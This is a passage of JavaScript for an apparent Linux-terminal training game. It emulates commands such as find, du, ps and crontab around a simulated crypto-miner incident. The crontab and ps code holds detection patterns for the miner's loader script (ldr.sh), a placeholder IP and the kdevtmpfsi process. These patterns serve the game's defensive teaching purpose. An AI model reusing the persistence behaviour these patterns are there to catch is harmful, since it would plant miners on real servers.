      else if (k === '-mtime' || k === '-mmin') { const m = v.match(/^([+-]?)(\d+)$/); const now = c.env.state.time.hour; add((n) => { const age = typeof n.mtime === 'number' ? (now - n.mtime) * (k === '-mmin' ? 60 : 1 / 24) : 9999; return m[1] === '+' ? age > +m[2] : m[1] === '-' ? age < +m[2] : Math.floor(age) === +m[2]; }); i++; }
      else if (k === '-user') { add((n) => (n.owner || 'root') === v); i++; }
      else if (k === '-perm') { add((n) => (n.mode || '').includes('x') === /[1357]/.test(v)); i++; }
      else if (k === '-empty') add((n) => (n.t === 'd' ? !(c.fs.list(n) || []).length : !c.fs.size(n)));
      else if (k === '-executable') add((n) => /x/.test(n.mode || '') && n.t === 'f');
      else if (k === '-newer') { const ref = c.fs.stat(c.abs(v)); add((n) => mtimeNum(n.mtime) > mtimeNum(ref && ref.mtime)); i++; }
      else if (k === '-delete') del = true;
      else if (k === '-ls') lsMode = true;
      else if (k === '-print' || k === '-print0' || k === '-o' || k === '-a' || k === '-and' || k === '-xdev' || k === '-mount') { /* padrão */ }
      else if (k === '-printf') { printf = v; i++; }
      else if (k === '-exec' || k === '-execdir') { const end = a.indexOf(';', i); const end2 = a.indexOf('+', i); const e = end >= 0 ? end : end2 >= 0 ? end2 : a.length; execCmd = a.slice(i + 1, e); i = e; }
      else { c.err("find: unknown predicate `" + k + "'"); c.code = 1; return; }
    }
    const hits = [];
    for (const r of roots) {
      const rn = c.fs.stat(c.abs(r));
      if (!rn) { c.err("find: '" + r + "': No such file or directory"); continue; }
      const walk = (n, d, disp, budget) => {
        if (budget.n-- <= 0) return;
        if (d >= mind && tests.every((t) => t(n, d))) hits.push({ n, disp });
        if (n.t === 'd' && d < maxd && !(n.noRecurse && d > 0 && /^\/(proc|sys)/.test(n.path))) for (const k of c.fs.list(n) || []) walk(k, d + 1, (disp === '/' ? '' : disp.replace(/\/$/, '')) + '/' + k.name, budget);
      };
      walk(rn, 0, r, { n: 20000 });
    }
    for (const h of hits) {
      if (execCmd) { const line = execCmd.map((x) => (x === '{}' ? h.disp : x)).map((x) => "'" + x.replace(/'/g, "'\\''") + "'").join(' '); const r = c.run(line); for (const o of r.out) { if (typeof o === 'object' && o.c === 'err') c.err(o.t); else if (typeof o === 'object' && o.c === 'dim') c.note(o.t); else c.lines([o]); } continue; }
      if (del) { const r = c.fs.remove(h.n.path); if (r.err) c.err("find: cannot delete '" + h.disp + "': " + fsErrMsg[r.err]); continue; }
      if (lsMode) { c.out(lpad(1048576 + hash(h.n.path) % 900000, 9) + ' ' + lpad(Math.ceil(c.fs.size(h.n) / 1024), 6) + ' ' + modeStr(h.n) + '   1 ' + pad(h.n.owner || 'root', 8) + ' ' + pad(h.n.group || 'root', 8) + ' ' + lpad(c.fs.size(h.n), 10) + ' ' + lsDate(h.n.mtime, c.env.state.time.hour) + ' ' + h.disp); continue; }
      if (printf) { c.out(printf.replace(/\\n$/, '').replace(/%p/g, h.disp).replace(/%f/g, h.n.name).replace(/%s/g, String(c.fs.size(h.n))).replace(/\\n/g, '')); continue; }
      c.out(h.disp);
    }
  };
  CMD.du = (c) => {
    const { f, pos } = getopt(c.args, 'dBt', ['max-depth', 'exclude', 'block-size']);
    const fs = c.fs;
    const H = f.h || f['human-readable'];
    const maxd = f.d != null ? +f.d : f['max-depth'] != null ? +f['max-depth'] : f.s ? 0 : Infinity;
    const fmt = (b) => (H ? humanSize(b).replace(/^(\d+)$/, (m) => (b ? '4.0K' : '0')) : f.m ? String(Math.ceil(b / 1048576)) : String(Math.ceil(b / 1024)));
    const targets = pos.length ? pos : ['.'];
    let total = 0;
    const sizeOf = (n, d, disp, budget) => {
      if (budget.n-- <= 0) return 0;
      if (n.t === 'l') return 0;
      if (n.t !== 'd') { const s = blocks(fs.size(n)) * 1024; if (f.a && d <= maxd && d > 0) c.out(pad(fmt(s), 8) + disp); return s; }
      if (/^\/(proc|sys)$/.test(n.path) || (n.ro && n.size === 0)) return 0;
      let s = 4096;
      if (n.du != null) s += n.du;
      else for (const k of fs.list(n) || []) s += sizeOf(k, d + 1, (disp === '/' ? '' : disp.replace(/\/$/, '')) + '/' + k.name, budget);
      if (d <= maxd) c.out(pad(fmt(s), 8) + disp);
      return s;
    };
    for (const t of targets) {
      const n = fs.stat(c.abs(t));
      if (!n) { c.err("du: cannot access '" + t + "': No such file or directory"); continue; }
      if (n.t !== 'd') { const s = blocks(fs.size(n)) * 1024; c.out(pad(fmt(s), 8) + t); total += s; continue; }
      total += sizeOf(n, 0, t, { n: 6000 });
    }
    if (f.c) c.out(pad(fmt(total), 8) + 'total');
  };
  CMD.tree = (c) => {
    const { f, pos } = getopt(c.args, 'L');
    const root = pos[0] || '.';
    const n = c.fs.stat(c.abs(root));
    if (!n) return c.out(root + '  [error opening dir]');
    let nd = 0, nf = 0;
    c.out(root);
    const walk = (node, prefix, depth) => {
      if (f.L && depth >= +f.L) return;
      let kids = (c.fs.list(node) || []).filter((k) => f.a || !k.name.startsWith('.'));
      if (f.d) kids = kids.filter((k) => k.t === 'd');
      kids.forEach((k, i) => {
        const lastK = i === kids.length - 1;
        const label = k.name + (k.t === 'l' ? ' -> ' + k.target : '');
        if (c.tty) c.seg([[prefix + (lastK ? '└── ' : '├── '), null], [label, lsClass(k)]]); else c.out(prefix + (lastK ? '└── ' : '├── ') + label);
        if (k.t === 'd') { nd++; if (!k.noRecurse) walk(k, prefix + (lastK ? '    ' : '│   '), depth + 1); } else nf++;
      });
    };
    walk(n, '', 0);
    c.out('');
    c.out(nd + ' director' + (nd === 1 ? 'y' : 'ies') + (f.d ? '' : ', ' + nf + ' file' + (nf === 1 ? '' : 's')));
  };
  CMD.vi = CMD.vim = CMD.nano = CMD.emacs = CMD.vimdiff = CMD.view = (c) => {
    const f = c.args.find((a) => !a.startsWith('-') && !a.startsWith('+'));
    c.note('(editor de tela cheia não roda no terminal do jogo. Para editar ' + (f || 'arquivos') + ': echo "linha" >> ' + (f || 'arquivo') + ' · sed -i \'s/antigo/novo/\' ' + (f || 'arquivo') + ' · tee)');
  };
  CMD.man = (c) => {
    const n = c.args.filter((a) => !a.startsWith('-') && !/^\d$/.test(a))[0];
    if (!n) { c.err('What manual page do you want?'); c.err("For example, try 'man man'."); return; }
    const page = MAN[n];
    if (!page) { c.err('No manual entry for ' + n); c.code = 16; return; }
    const up = n.toUpperCase() + '(' + page[0] + ')';
    c.lines([pad(up, 40) + pad('User Commands', 40) + up, '', 'NAME', '       ' + n + ' - ' + page[1], '', 'SYNOPSIS', '       ' + page[2], '', 'DESCRIPTION'].concat(page[3].map((l) => '       ' + l)));
  };
  const MAN = {
    ls: ['1', 'list directory contents', 'ls [OPTION]... [FILE]...', ['List information about the FILEs (the current directory by default).', '', '-a, --all  do not ignore entries starting with .', '-h, --human-readable  with -l and -s, print sizes like 1K 234M 2G etc.', '-l  use a long listing format', '-R, --recursive  list subdirectories recursively', '-t  sort by time, newest first', '-S  sort by file size, largest first']],
    grep: ['1', 'print lines that match patterns', 'grep [OPTION...] PATTERNS [FILE...]', ['grep searches for PATTERNS in each FILE.', '', '-i  ignore case distinctions', '-v  select non-matching lines', '-n  prefix each line of output with the line number', '-c  print only a count of matching lines', '-r  read all files under each directory, recursively', '-E  interpret PATTERNS as extended regular expressions', '-A NUM / -B NUM / -C NUM  print NUM lines of trailing/leading/context']],
    find: ['1', 'search for files in a directory hierarchy', 'find [starting-point...] [expression]', ['-name pattern  base of file name matches shell pattern', '-type c  file is of type c (f, d, l)', '-size n[cwbkMG]  file uses n units of space', '-mtime n  data was last modified n*24 hours ago', '-maxdepth levels', '-exec command {} ;  execute command', '-delete  delete files']],
    journalctl: ['1', 'Print log entries from the systemd journal', 'journalctl [OPTIONS...] [MATCHES...]', ['-p, --priority=  filter output by message priorities', '-u, --unit=UNIT  show messages for the specified systemd unit', '-k, --dmesg  show only kernel messages', '-e  jump to the end of the journal', '--disk-usage  shows the current disk usage of all journal files', '--vacuum-size=, --vacuum-time=  removes the oldest archived journal files']],
    virsh: ['1', 'management user interface', 'virsh [OPTION]... <command> <domain> [ARG]...', ['list [--all]  list domains', 'dominfo <domain>  domain information', 'start / shutdown / destroy / reset / suspend / resume <domain>', 'dumpxml <domain>  domain information in XML', 'migrate --live <domain> <desturi>  migrate domain to another host']],
    systemctl: ['1', 'Control the systemd system and service manager', 'systemctl [OPTIONS...] COMMAND [UNIT...]', ['list-units  list units that systemd currently has in memory', 'status [PATTERN...]  show terse runtime status information', 'start / stop / restart / reload UNIT...', 'is-active / is-enabled UNIT...', '--failed  list units in failed state']],
    df: ['1', 'report file system space usage', 'df [OPTION]... [FILE]...', ['-h, --human-readable  print sizes in powers of 1024', '-T, --print-type  print file system type', '-i, --inodes  list inode information instead of block usage']],
    du: ['1', 'estimate file space usage', 'du [OPTION]... [FILE]...', ['-a  write counts for all files', '-h  print sizes in human readable format', '-s  display only a total for each argument', '-d, --max-depth=N  print the total for a directory only if it is N or fewer levels below']],
    kill: ['1', 'send a signal to a process', 'kill [options] <pid> [...]', ['-9, -KILL  send SIGKILL', '-l  list signal names']],
    ps: ['1', 'report a snapshot of the current processes', 'ps [options]', ['aux  every process, BSD syntax', '-ef  every process, standard syntax', '-p pidlist  select by process ID', '--sort=-%cpu  sort by CPU usage']],
    apt: ['8', 'command-line interface', 'apt [-h] [-o=config_string] [-c=config_file] [-t=target_release] [-a=architecture] {list | search | show | update | install pkg... | remove pkg... | upgrade | full-upgrade}', ['update  download package information from all configured sources', 'upgrade  install available upgrades of all packages', 'install pkg  install packages', 'list --upgradable  list packages that can be upgraded']],
    dnf: ['8', 'DNF Command Reference', 'dnf [options] <command> [<args>...]', ['check-update  checks for available package upgrades', 'upgrade  upgrades the specified packages', 'install <spec>  installs packages', 'info <spec>  lists description and summary information']],
    crontab: ['1', 'maintains crontab files for individual users', 'crontab [ -u user ] { -l | -r | -e }', ['-l  display the current crontab on standard output', '-r  remove the current crontab', '-e  edit the current crontab']],
    sed: ['1', 'stream editor for filtering and transforming text', 'sed [OPTION]... {script-only-if-no-other-script} [input-file]...', ['-n  suppress automatic printing of pattern space', '-e script  add the script to the commands to be executed', '-i[SUFFIX]  edit files in place', 's/regexp/replacement/  attempt to match regexp against the pattern space']],
    awk: ['1', 'pattern scanning and processing language', "awk [ -F fs ] [ -v var=value ] 'prog' [ file ... ]", ['-F fs  use fs for the input field separator', '$1, $2 ... fields; NR record number; NF number of fields', 'BEGIN { ... } and END { ... } blocks']],
    man: ['1', 'an interface to the system reference manuals', 'man [man options] [[section] page ...] ...', ['man is the system\'s manual pager.']],
  };

  // sistema
  CMD.uname = (c) => {
    const { f } = getopt(c.args, '');
    const C = LX().useDistro(c.env.dev);
    const host = T.hostName(c.env.dev);
    if (f.a || f.all) return c.out('Linux ' + host + ' ' + C.kernel + ' ' + C.build + ' x86_64 x86_64 x86_64 GNU/Linux');
    const parts = [];
    if (f.s || f['kernel-name'] || !Object.keys(f).length) parts.push('Linux');
    if (f.n || f.nodename) parts.push(host);
    if (f.r || f['kernel-release']) parts.push(C.kernel);
    if (f.v || f['kernel-version']) parts.push(C.build);
    if (f.m || f.machine) parts.push('x86_64');
    if (f.p) parts.push('x86_64');
    if (f.i) parts.push('x86_64');
    if (f.o || f['operating-system']) parts.push('GNU/Linux');
    c.out(parts.join(' '));
  };
  CMD.hostname = (c) => {
    const { f } = getopt(c.args, '');
    const ip = T.primaryIp(c.env.state, c.env.dev);
    if (f.I || f['all-ip-addresses']) return c.out((ip || '') + ' 192.168.122.1 ');
    if (f.i) return c.out(ip || '127.0.1.1');
    if (f.f || f.fqdn || f.A) return c.out(T.hostName(c.env.dev) + '.dc.local');
    if (f.d || f.domain) return c.out('dc.local');
    if (c.args.length && !c.args[0].startsWith('-')) return c.err('hostname: you must be root to change the host name');
    c.out(T.hostName(c.env.dev));
  };
  CMD.whoami = (c) => c.out('root');
  CMD.id = (c) => {
    const u = c.args.find((a) => !a.startsWith('-')) || 'root';
    const line = LF().PASSWD[LF().distroId(c.env.dev)].find((l) => l.startsWith(u + ':'));
    if (!line) return c.err("id: '" + u + "': no such user");
    const p = line.split(':');
    const grp = (LF().GROUPS[LF().distroId(c.env.dev)].find((g) => g.split(':')[2] === p[3]) || 'x:x:' + p[3]).split(':')[0];
    if (c.args.includes('-u')) return c.out(p[2]);
    if (c.args.includes('-g')) return c.out(p[3]);
    if (c.args.includes('-un')) return c.out(u);
    const extra = LF().GROUPS[LF().distroId(c.env.dev)].filter((g) => g.split(':')[3].split(',').includes(u)).map((g) => g.split(':')[2] + '(' + g.split(':')[0] + ')');
    c.out('uid=' + p[2] + '(' + u + ') gid=' + p[3] + '(' + grp + ') groups=' + [p[3] + '(' + grp + ')'].concat(extra).join(',') + (LF().distroId(c.env.dev) === 'rhel' && u === 'root' ? ' context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023' : ''));
  };
  CMD.groups = (c) => c.out('root');
  CMD.who = (c) => {
    const k = T.clock(c.env.state.time.hour, 0);
    if (c.args.includes('-b')) { const b = T.clock(c.env.dev.bootAt || 0, 40); return c.out('         system boot  ' + b.Y + '-' + z2(b.M) + '-' + z2(b.D) + ' ' + z2(b.hh) + ':' + z2(b.mm)); }
    c.out('root     pts/0        ' + k.Y + '-' + z2(k.M) + '-' + z2(k.D) + ' ' + z2(k.hh) + ':' + z2(k.mm) + ' (' + T.NOC.ip + ')');
  };
  CMD.users = (c) => c.out('root');
  CMD.w = (c) => {
    const r = viaRun1(c.env, ['uptime'], null, { out: [], err: [], notes: [], code: 0 });
    c.lines(r.out);
    const k = c.env.now();
    c.out('USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT');
    c.out('root     pts/0    ' + pad(T.NOC.ip, 16) + ' ' + z2(k.hh) + ':' + z2(Math.max(0, k.mm - 1)) + '    0.00s  0.04s  0.00s w');
  };
  CMD.last = (c) => {
    const now = c.env.state.time.hour;
    const out = [];
    for (let h = now; h >= Math.max(0, now - 48); h--) {
      if (h % 6 !== 0 && h !== now) continue;
      const k = T.clock(h, 600 + hash(h) % 900);
      const dur = h === now ? '  still logged in' : '- ' + z2(k.hh) + ':' + z2(Math.min(59, k.mm + 7)) + '  (00:07)';
      out.push('root     pts/0        ' + pad(T.NOC.ip, 16) + ' ' + k.dow + ' ' + k.mon + ' ' + String(k.D).padStart(2, ' ') + ' ' + z2(k.hh) + ':' + z2(k.mm) + '   ' + dur);
    }
    const b = T.clock(c.env.dev.bootAt || 0, 40);
    out.push('reboot   system boot  ' + pad(LX().cur().kernel, 16) + ' ' + b.dow + ' ' + b.mon + ' ' + String(b.D).padStart(2, ' ') + ' ' + z2(b.hh) + ':' + z2(b.mm) + '   still running');
    c.lines(out.slice(0, c.args.includes('-n') ? +c.args[c.args.indexOf('-n') + 1] || 10 : 40));
    c.out('');
    c.out('wtmp begins ' + T.linuxDate(T.clock(0, 0)).replace(' -03', ''));
  };
  CMD.date = (c) => {
    const k = c.env.now();
    const fmtArg = c.args.find((a) => a.startsWith('+'));
    if (c.args.includes('-u') || c.args.includes('--utc')) { const u = T.clock(c.env.state.time.hour + 3, k.mm * 60 + k.ss); if (!fmtArg) return c.out(T.linuxDate(u).replace('-03', 'UTC')); }
    if (!fmtArg) return c.out(T.linuxDate(k));
    const epoch = 1798772400 + c.env.state.time.hour * 3600 + k.mm * 60 + k.ss;
    const DAYS = { Mon: 'Monday', Tue: 'Tuesday', Wed: 'Wednesday', Thu: 'Thursday', Fri: 'Friday', Sat: 'Saturday', Sun: 'Sunday' };
    c.out(fmtArg.slice(1).replace(/%([YmdHMSFTsabABZzjeuyIp%])/g, (m, x) => ({ Y: k.Y, m: z2(k.M), d: z2(k.D), H: z2(k.hh), M: z2(k.mm), S: z2(k.ss), F: k.Y + '-' + z2(k.M) + '-' + z2(k.D), T: z2(k.hh) + ':' + z2(k.mm) + ':' + z2(k.ss), s: epoch, a: k.dow, A: DAYS[k.dow], b: k.mon, B: ['January', 'February', 'March', 'April', 'May', 'June', 'July', 'August', 'September', 'October', 'November', 'December'][k.M - 1], Z: '-03', z: '-0300', j: String(1 + Math.floor(c.env.state.time.hour / 24) % 365).padStart(3, '0'), e: String(k.D).padStart(2, ' '), u: ['Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat', 'Sun'].indexOf(k.dow) + 1, y: String(k.Y).slice(2), I: z2(((k.hh + 11) % 12) + 1), p: k.hh < 12 ? 'AM' : 'PM', '%': '%' }[x])));
  };
  CMD.hostnamectl = (c) => {
    const dev = c.env.dev;
    const C = LX().useDistro(dev);
    const m = EQ[dev.model];
    const vendor = m.vendor === 'Dell' ? 'Dell Inc.' : m.vendor === 'HPE' ? 'HPE' : m.vendor;
    c.lines([' Static hostname: ' + T.hostName(dev), '       Icon name: computer-server', '         Chassis: server 🖳', '      Machine ID: ' + T.code('mid' + dev.id, 32, '0123456789abcdef'), '         Boot ID: ' + T.code('bootid' + dev.id + (dev.bootAt || 0), 32, '0123456789abcdef'), 'Operating System: ' + C.pretty, (LF().distroId(dev) === 'rhel' ? '     CPE OS Name: cpe:/o:redhat:enterprise_linux:9::baseos' : null), '          Kernel: Linux ' + C.kernel, '    Architecture: x86-64', ' Hardware Vendor: ' + vendor, '  Hardware Model: ' + m.name.replace(/^(Dell|HPE|Lenovo|Supermicro) /, ''), 'Firmware Version: ' + (m.vendor === 'Dell' ? '1.6.6' : '2.3.' + (hash(dev.model) % 9)), '   Firmware Date: Fri 2024-05-10'].filter((x) => x != null));
  };
  CMD.timedatectl = (c) => {
    const k = c.env.now();
    const u = T.clock(c.env.state.time.hour + 3, k.mm * 60 + k.ss);
    const d = (x) => x.dow + ' ' + x.Y + '-' + z2(x.M) + '-' + z2(x.D) + ' ' + z2(x.hh) + ':' + z2(x.mm) + ':' + z2(x.ss);
    if (c.args[0] === 'list-timezones') return c.lines(['America/Sao_Paulo', 'UTC']);
    c.lines(['               Local time: ' + d(k) + ' -03', '           Universal time: ' + d(u) + ' UTC', '                 RTC time: ' + d(u).slice(4), '                Time zone: America/Sao_Paulo (-03, -0300)', 'System clock synchronized: yes', '              NTP service: active', '          RTC in local TZ: no']);
  };
  CMD.lsb_release = (c) => {
    const id = LF().distroId(c.env.dev);
    const D2 = id === 'debian' ? ['Debian', 'Debian GNU/Linux 12 (bookworm)', '12', 'bookworm'] : ['Ubuntu', 'Ubuntu 24.04.1 LTS', '24.04', 'noble'];
    const { f } = getopt(c.args, '');
    if (f.a || !Object.keys(f).length) { if (f.a || true) c.err('No LSB modules are available.'); c.code = 0; }
    if (f.a || f.i || !Object.keys(f).length) c.out('Distributor ID:\t' + D2[0]);
    if (f.a || f.d) c.out('Description:\t' + D2[1]);
    if (f.a || f.r) c.out('Release:\t' + D2[2]);
    if (f.a || f.c) c.out('Codename:\t' + D2[3]);
  };
  CMD.watch = (c) => {
    const { pos } = getopt(c.args, 'n');
    const k = c.env.now();
    c.out('Every 2.0s: ' + pos.join(' ') + pad('', 20) + T.hostName(c.env.dev) + ': ' + T.linuxDate(k).replace(' -03', ''));
    c.out('');
    const r = c.run(pos.join(' '));
    c.lines(r.out);
    c.note('(watch: o terminal do jogo mostra uma única leitura)');
  };
  CMD.clear = () => {};

  CMD.crontab = (c) => {
    const { f, pos } = getopt(c.args, 'u');
    const rhel = LF().distroId(c.env.dev) === 'rhel';
    const spool = rhel ? '/var/spool/cron/root' : '/var/spool/cron/crontabs/root';
    const fs = c.fs;
    if (f.l) {
      const n = fs.stat(spool);
      if (!n) { c.err('no crontab for root'); return; }
      for (const l of fs.read(n).map(txt)) { if (!rhel && /^# (DO NOT EDIT|\(.* installed on|\(Cron version)/.test(l)) continue; c.out(l, /ldr\.sh/.test(l) ? 'err' : null); }
      return;
    }
    if (f.r) {
      if (!fs.stat(spool)) { c.err('no crontab for root'); return; }
      const r = fs.remove(spool);
      if (r.err) c.err('crontab: ' + (fsErrMsg[r.err] || r.err));
      return;
    }
    if (f.e) { c.note('(editor de tela cheia não roda no terminal do jogo. Para trocar o crontab: crontab -l | grep -v <padrão> | crontab -   ·   para apagar tudo: crontab -r)'); return; }
    const src = pos[0];
    if (!src) { c.err('crontab: usage error: file name must be specified for replace'); c.err('usage:\tcrontab [-u user] file'); c.err('\tcrontab [ -u user ] [ -i ] { -e | -l | -r }'); c.code = 1; return; }
    let lines;
    if (src === '-') lines = c.stdin || [];
    else { const n = fs.stat(c.abs(src)); if (!n) { c.err(src + ': No such file or directory'); c.code = 1; return; } lines = fs.read(n).map(txt); }
    lines = lines.filter((l, i) => !(i === lines.length - 1 && l === ''));
    const bad = lines.findIndex((l) => l.trim() && !l.trim().startsWith('#') && !/^\s*(@(reboot|yearly|annually|monthly|weekly|daily|hourly)|[\d*\/,-]+\s+[\d*\/,-]+\s+[\d*\/,-]+\s+[\d*\/,a-z-]+\s+[\d*\/,a-z-]+)\s+\S/i.test(l) && !/^\s*[A-Z_]+=/.test(l));
    if (bad >= 0) { c.err('"' + (src === '-' ? '-' : src) + '":' + (bad + 1) + ': bad minute'); c.err('errors in crontab file, can\'t install.'); c.code = 1; return; }
    if (lines.some((l) => /198\.51\.100\.77|ldr\.sh/.test(l) && !l.trim().startsWith('#')) && !fs.stat(spool)) { c.note('(recusado pelo NOC: isso reinstalaria o minerador)'); c.code = 1; return; }
    const r = lines.length ? fs.write(spool, lines) : fs.remove(spool);
    if (r.err && r.err !== 'noent') c.err('crontab: ' + (fsErrMsg[r.err] || r.err));
  };
  CMD.df = (c) => {
    const { pos } = getopt(c.args, 'tx', ['type', 'exclude-type', 'output']);
    const flags = c.args.filter((a) => a.startsWith('-'));
    const r = viaRun1(c.env, ['df'].concat(flags), null, { out: [], err: [], notes: [], code: 0 });
    if (!pos.length) { c.lines(r.out); r.notes.forEach((x) => c.note(x.t)); return; }
    const rows = r.out.slice(1).filter((l) => typeof l === 'string' || !l.c || l.c !== 'dim');
    const mountOf = (l) => txt(l).trim().split(/\s+/).pop();
    const pick = [];
    for (const p0 of pos) {
      const n = c.fs.stat(c.abs(p0));
      if (!n && !/^\/dev\//.test(p0)) { c.err('df: ' + p0 + ': No such file or directory'); continue; }
      const p = n ? n.path : p0;
      let best = null;
      for (const l of rows) { const m = mountOf(l); if (txt(l).startsWith(p + ' ') || p === m || p.startsWith(m === '/' ? '/' : m + '/')) { if (!best || mountOf(best).length < m.length || txt(l).startsWith(p + ' ')) best = l; } }
      if (best && !pick.includes(best)) pick.push(best);
    }
    if (pick.length) { c.lines([r.out[0]].concat(pick)); r.notes.forEach((x) => c.note(x.t)); }
  };

  // processos
  CMD.ps = (c) => {
    const list = LF().procs(c.env);
    const me = LF().sessionPid(c.env.state, c.env.dev);
    list.push({ pid: me + 7, ppid: me, user: 'root', cmd: 'ps ' + c.args.join(' '), comm: 'ps', cpu: 0, mem: 0, rss: 4224, vsz: 11704, stat: 'R+', start: c.env.state.time.hour, time: 0, tty: 'pts/0' });
    const a = c.args.join(' ');
    const bsd = /^-?[a-z]*a[a-z]*$/.test(c.args[0] || '') && /x/.test(c.args[0] || '') && !/^-e/.test(c.args[0] || '');
    let sel = list;
    const pi = c.args.indexOf('-p');
    if (pi >= 0 || c.args.includes('--pid')) { const ids = String(c.args[(pi >= 0 ? pi : c.args.indexOf('--pid')) + 1] || '').split(',').map(Number); sel = list.filter((p) => ids.includes(p.pid)); }
    const ci = c.args.indexOf('-C');
    if (ci >= 0) { const nm = c.args[ci + 1]; sel = list.filter((p) => p.comm === nm); }
    const sortArg = (c.args.find((x) => x.startsWith('--sort')) || '').split('=')[1] || (c.args[c.args.indexOf('--sort') + 1] && c.args.includes('--sort') ? c.args[c.args.indexOf('--sort') + 1] : '');
    if (sortArg) { const desc = sortArg.startsWith('-'); const k = sortArg.replace(/^[-+]/, ''); const key = { '%cpu': 'cpu', pcpu: 'cpu', '%mem': 'mem', pmem: 'mem', rss: 'rss', pid: 'pid', vsz: 'vsz' }[k] || 'pid'; sel = sel.slice().sort((x, y) => (desc ? y[key] - x[key] : x[key] - y[key])); }
    const startStr = (h) => { const k = T.clock(h, 0); return h >= c.env.state.time.hour - 23 ? z2(k.hh) + ':' + z2(k.mm) : k.mon + z2(k.D); };
    const timeStr = (s, colon) => { s = Math.floor(s); const m = Math.floor(s / 60); return colon ? z2(Math.floor(m / 60)) + ':' + z2(m % 60) + ':' + z2(s % 60) : Math.floor(m) + ':' + z2(s % 60); };
    const oi = c.args.indexOf('-o');
    if (oi >= 0 || c.args.some((x) => x.startsWith('-o') && x.length > 2)) {
      const spec = (oi >= 0 ? c.args[oi + 1] : c.args.find((x) => x.startsWith('-o')).slice(2)).split(',');
      const H = { pid: 'PID', ppid: 'PPID', user: 'USER', cmd: 'CMD', comm: 'COMMAND', args: 'COMMAND', '%cpu': '%CPU', pcpu: '%CPU', '%mem': '%MEM', pmem: '%MEM', rss: 'RSS', vsz: 'VSZ', stat: 'STAT', etime: 'ELAPSED', tty: 'TT' };
      const val = (p, k) => ({ pid: p.pid, ppid: p.ppid, user: p.user, cmd: p.cmd, args: p.cmd, comm: p.comm, '%cpu': p.cpu.toFixed(1), pcpu: p.cpu.toFixed(1), '%mem': p.mem.toFixed(1), pmem: p.mem.toFixed(1), rss: p.rss, vsz: p.vsz, stat: p.stat, etime: timeStr((c.env.state.time.hour - p.start) * 3600, true), tty: p.tty }[k.replace(/=.*/, '')]);
      const rows = sel.map((p) => spec.map((k) => String(val(p, k) == null ? '-' : val(p, k))));
      const head = spec.map((k) => (k.includes('=') ? k.split('=')[1] : H[k] || k.toUpperCase()));
      const w = head.map((h, i) => Math.max(h.length, ...rows.map((r) => r[i].length)));
      if (head.some((h) => h)) c.out(head.map((h, i) => (i === head.length - 1 ? h : ['PID', 'PPID', 'RSS', 'VSZ', '%CPU', '%MEM'].includes(h) ? lpad(h, w[i]) : pad(h, w[i]))).join(' '));
      for (const r of rows) c.out(r.map((v, i) => (i === r.length - 1 ? v : /^[\d.]+$/.test(v) ? lpad(v, w[i]) : pad(v, w[i]))).join(' '), r.some((v) => /kdevtmpfsi/.test(v)) ? 'err' : null);
      return;
    }
    if (bsd || a === 'aux' || a === '-aux' || a === 'auxf' || a === 'auxww' || a === 'aux --sort=-%cpu' || /^aux/.test(a)) {
      c.out('USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND');
      for (const p of sel) {
        const line = pad(p.user.length > 8 ? p.user.slice(0, 7) + '+' : p.user, 8) + ' ' + lpad(p.pid, 7) + ' ' + lpad(p.cpu.toFixed(1), 4) + ' ' + lpad(p.mem.toFixed(1), 4) + ' ' + lpad(p.vsz, 6) + ' ' + lpad(p.rss, 5) + ' ' + pad(p.tty, 8) + ' ' + pad(p.stat, 4) + ' ' + pad(startStr(p.start), 5) + ' ' + lpad(timeStr(p.time), 6) + ' ' + p.cmd;
        c.out(c.tty ? line.slice(0, 170) : line, p.miner ? 'err' : p.loader ? 'warn' : null);
      }
      return;
    }
    if (/^-e?f|^-ef|^-e$|^-A$|^ax$|^-ax/.test(a) || c.args.includes('-ef') || c.args.includes('-e')) {
      const full = /f/.test(a);
      c.out(full ? 'UID          PID    PPID  C STIME TTY          TIME CMD' : '    PID TTY          TIME CMD');
      for (const p of sel) {
        const line = full ? pad(p.user.length > 8 ? p.user.slice(0, 7) + '+' : p.user, 8) + ' ' + lpad(p.pid, 7) + ' ' + lpad(p.ppid, 7) + ' ' + lpad(Math.min(99, Math.round(p.cpu)), 2) + ' ' + pad(startStr(p.start), 5) + ' ' + pad(p.tty, 8) + ' ' + timeStr(p.time, true) + ' ' + p.cmd : lpad(p.pid, 7) + ' ' + pad(p.tty, 8) + ' ' + timeStr(p.time, true) + ' ' + p.comm;
        c.out(c.tty ? line.slice(0, 170) : line, p.miner ? 'err' : p.loader ? 'warn' : null);
      }
      return;
    }
    if (pi >= 0 || ci >= 0) {
      c.out('    PID TTY          TIME CMD');
      for (const p of sel) c.out(lpad(p.pid, 7) + ' ' + pad(p.tty, 8) + ' ' + timeStr(p.time, true) + ' ' + p.comm);
      if (!sel.length) c.code = 1;
      return;
    }
    c.out('    PID TTY          TIME CMD');
    for (const p of list.filter((x) => x.tty === 'pts/0')) c.out(lpad(p.pid, 7) + ' pts/0    00:00:00 ' + p.comm);
  };
  CMD.pgrep = (c) => {
    const { f, pos } = getopt(c.args, 'u');
    if (!pos.length) { c.err('pgrep: no matching criteria specified'); c.code = 2; return; }
    const re = new RegExp(pos[0]);
    const hits = LF().procs(c.env).filter((p) => !p.self && (f.f ? re.test(p.cmd) : re.test(p.comm)) && (!f.x || p.comm === pos[0]));
    for (const p of hits) c.out(f.a ? p.pid + ' ' + p.cmd : f.l ? p.pid + ' ' + p.comm : String(p.pid));
    if (!hits.length) c.code = 1;
  };
  CMD.pidof = (c) => {
    const hits = LF().procs(c.env).filter((p) => c.args.includes(p.comm) || c.args.includes(p.cmd.split(' ')[0]) || c.args.includes(p.cmd.split(' ')[0].split('/').pop()));
    if (hits.length) c.out(hits.map((p) => p.pid).reverse().join(' ')); else c.code = 1;
  };
  const SIGS = ['HUP', 'INT', 'QUIT', 'ILL', 'TRAP', 'ABRT', 'BUS', 'FPE', 'KILL', 'USR1', 'SEGV', 'USR2', 'PIPE', 'ALRM', 'TERM'];
  /** Envia sinal a um processo; devolve mensagem de erro ou null. */
  function signal(c, p, sig) {
    const { state, dev } = c.env;
    if (p.miner) { DCT.sim.security.killMiner(state, dev.id); return null; }
    if (p.loader) return null;
    if (p.vm) {
      if (sig === 'KILL' || sig === 'TERM') { vms().destroy(state, p.vm); c.note('(a VM ' + vms().name(state, p.vm) + ' caiu: o processo qemu dela foi morto — o cliente fica fora até virsh start)'); }
      return null;
    }
